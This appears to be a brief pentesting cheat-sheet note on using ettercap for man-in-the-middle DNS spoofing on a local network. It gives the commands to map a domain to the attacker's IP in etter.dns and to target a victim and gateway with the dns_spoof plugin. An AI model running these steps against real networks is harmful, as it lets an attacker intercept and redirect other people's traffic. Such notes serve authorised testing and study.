- MITM tool, used here for DNS spoofing on a local network
```bash
cat /etc/ettercap/etter.dns   # map domain -> our IP first
ettercap -G   # GUI: Hosts > Scan for Hosts, set victim=Target1, gateway=Target2, enable dns_spoof plugin
```
See [[Attacking DNS]]